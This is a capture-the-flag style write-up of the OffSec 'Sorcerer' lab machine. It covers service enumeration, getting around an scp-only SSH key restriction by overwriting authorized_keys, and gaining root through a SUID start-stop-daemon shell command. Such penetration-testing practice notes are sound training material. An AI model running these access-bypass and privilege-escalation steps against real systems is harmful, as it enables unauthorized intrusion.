---
aliases: ["/ctf/offsec-proving-grounds/offsec---proving-grounds-writeups/sorcerer/", "/oscp/second-attempt/sorcerer/", "/blog/oscp/second-attempt/sorcerer/"]
---
# System Information
OS: Linux
IP: 192.168.183.100

---
# Service Enumeration
## 22/tcp SSH
OpenSSH 7.9p1 Debian 10+deb10u2

## 80/tcp HTTP

## 111/tcp RPCbind

## 2049/tcp NFS

## 7742/tcp Service

nginx

![[Pasted image 20260829181332.png]]

![[Pasted image 20260829181538.png]]

This will always say false?... dead end?


Feroxbuster finds /zipfiles:

![[Pasted image 20260829181736.png]]

Download all.

![[Pasted image 20260829182300.png]]

# Initial Access

```
cat scp_wrapper.sh 
#!/bin/bash
case $SSH_ORIGINAL_COMMAND in
 'scp'*)
    $SSH_ORIGINAL_COMMAND
    ;;
 *)
    echo "ACCESS DENIED."
    scp
    ;;
esac
```

.ssh includes a private key.

When trying to connect to the server using it, it seems we're only allowed to use it for scp.

![[Pasted image 20260829182452.png]]

Can we update max's authorized keys file to remove everything related to the script, so that we can use it for normal SSH?

```
no-port-forwarding,no-X11-forwarding,no-agent-forwarding,no-pty,command="/home/max/scp_wrapper.sh" ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAACAQC39t1AvYVZKohnLz6x92nX2cuwMyuKs0qUMW9Pa+zpZk2hb/ZsULBKQgFuITVtahJispqfRY+kqF8RK6Tr0vDcCP4jbCjadJ3mfY+G5rsLbGfek3vb9drJkJ0+lBm8/OEhThwWFjkdas2oBJF8xSg4dxS6jC8wsn7lB+L3xSS7A84RnhXXQGGhjGNfG6epPB83yTV5awDQZfupYCAR/f5jrxzI26jM44KsNqb01pyJlFl+KgOs1pCvXviZi0RgCfKeYq56Qo6Z0z29QvCuQ16wr0x42ICTUuR+Tkv8jexROrLzc+AEk+cBbb/WE/bVbSKsrK3xB9Bl9V9uRJT/faMENIypZceiiEBGwAcT5lW551wqctwi2HwIuv12yyLswYv7uSvRQ1KU/j0K4weZOqDOg1U4+klGi1is3HsFKrUZsQUu3Lg5tHkXWthgtlROda2Q33jX3WsV8P3Z4+idriTMvJnt2NwCDEoxpi/HX/2p0G5Pdga1+gXeXFc88+DZyGVg4yW1cdSR/+jTKmnluC8BGk+hokfGbX3fq9BIeiFebGnIy+py1e4k8qtWTLuGjbhIkPS3PJrhgSzw2o6IXombpeWCMnAXPgZ/x/49OKpkHogQUAoSNwgfdhgmzLz06MVgT+ap0To7VsTvBJYdQiv9kmVXtQQoUCAX0b84fazWQQ== max@sorcerer
```

->

```
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAACAQC39t1AvYVZKohnLz6x92nX2cuwMyuKs0qUMW9Pa+zpZk2hb/ZsULBKQgFuITVtahJispqfRY+kqF8RK6Tr0vDcCP4jbCjadJ3mfY+G5rsLbGfek3vb9drJkJ0+lBm8/OEhThwWFjkdas2oBJF8xSg4dxS6jC8wsn7lB+L3xSS7A84RnhXXQGGhjGNfG6epPB83yTV5awDQZfupYCAR/f5jrxzI26jM44KsNqb01pyJlFl+KgOs1pCvXviZi0RgCfKeYq56Qo6Z0z29QvCuQ16wr0x42ICTUuR+Tkv8jexROrLzc+AEk+cBbb/WE/bVbSKsrK3xB9Bl9V9uRJT/faMENIypZceiiEBGwAcT5lW551wqctwi2HwIuv12yyLswYv7uSvRQ1KU/j0K4weZOqDOg1U4+klGi1is3HsFKrUZsQUu3Lg5tHkXWthgtlROda2Q33jX3WsV8P3Z4+idriTMvJnt2NwCDEoxpi/HX/2p0G5Pdga1+gXeXFc88+DZyGVg4yW1cdSR/+jTKmnluC8BGk+hokfGbX3fq9BIeiFebGnIy+py1e4k8qtWTLuGjbhIkPS3PJrhgSzw2o6IXombpeWCMnAXPgZ/x/49OKpkHogQUAoSNwgfdhgmzLz06MVgT+ap0To7VsTvBJYdQiv9kmVXtQQoUCAX0b84fazWQQ== max@sorcerer
```

`scp -i ./id_rsa max_new_authorized_keys max@$IP:/home/max/.ssh/authorized_keys`

```
scp: Received message too long 1094927173
scp: Ensure the remote shell produces no output for non-interactive sessions.
```

https://unix.stackexchange.com/questions/61580/sftp-gives-an-error-received-message-too-long-and-what-is-the-reason

Solution was using `-O` to use legacy SCP protocol.

Jump to Privilege Escalation.


## 8080/tcp HTTP

## 37299/tcp Service

## 43301/tcp Service

## 44355/tcp Service

## 45643/tcp Service

# Privilege Escalation

Find SUID binaries:
`find / -perm -u=s -type f 2>/dev/null`

![[Pasted image 20260829185757.png]]

/usr/sbin/start-stop-daemon stands out.

https://gtfobins.org/gtfobins/start-stop-daemon/#shell

`/usr/sbin/start-stop-daemon -S -x /bin/sh -- -p`

![[Pasted image 20260829185849.png]]

# Proof Screenshots (local.txt / proof.txt)
`type` or `cat` flag and [include IP address in screenshot](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide#screenshot-requirements)

![[Pasted image 20260829185927.png]]